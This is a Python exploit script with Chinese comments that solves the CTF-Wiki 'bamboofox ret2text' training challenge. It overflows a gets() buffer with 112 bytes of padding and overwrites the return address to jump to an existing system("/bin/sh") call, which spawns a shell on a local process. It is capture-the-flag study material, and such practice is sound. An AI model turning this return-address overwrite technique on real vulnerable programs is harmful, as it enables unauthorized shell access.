#!/usr/bin/env python3
"""
ret2text —— 返回程序自身 .text 段中已有的 system("/bin/sh") 调用序列

程序：bamboofox ret2text（CTF-Wiki，i386，动态链接）
保护：Partial RELRO / No canary / NX enabled / No PIE（仅 NX）
漏洞：main() 中 gets(buf)，buf 仅 100 字节，可覆盖 saved ebp 与返回地址

关键观察：
  secure() 的反汇编在 0x0804863a 处是
      0x0804863a  mov dword ptr [esp], 0x8048763   ; "/bin/sh"
      0x08048641  call 0x8048490 <system@plt>
  返回地址覆盖成 0x0804863a 后，程序会先替我们把 system 的参数放到
  [esp]，再执行 call，因此 payload 只需要「填充 + 目标地址」。
"""

from common import *

TARGET = 0x0804863A
OFFSET = 112  # buf(100) + 8(saved ebp) + 4(返回地址) 之前的填充


def main():
    args = build_parser("ret2text exploit").parse_args()
    init()

    elf = ELF(bin_path("ret2text"))
    system_plt = elf.plt["system"]
    bin_sh = next(elf.search(b"/bin/sh"))

    log.info("system@plt         = %#x", system_plt)
    log.info("/bin/sh 字符串地址 = %#x", bin_sh)
    log.info("返回目标           = %#x (secure 内 mov [esp], \"/bin/sh\"; call system)", TARGET)

    # 用静态字节校验目标确实是「设置参数 + 调用 system」的序列
    check(elf.read(TARGET, 3) == b"\xc7\x04\x24", "0x804863a 处是 mov dword ptr [esp], imm32")
    check(elf.read(TARGET + 7, 1) == b"\xe8", "0x8048641 处是 call 指令")
    check(elf.read(bin_sh, 8) == b"/bin/sh\x00", "0x8048763 处是 /bin/sh 字符串")

    payload = flat(b"A" * OFFSET, p32(TARGET))
    log.info("payload = %d 字节填充 + p32(%#x)", OFFSET, TARGET)

    p = process(bin_path("ret2text"))
    p.recvuntil(b"anything?")
    p.sendline(payload)
    return finish(p, args)


if __name__ == "__main__":
    raise SystemExit(0 if main() else 1)
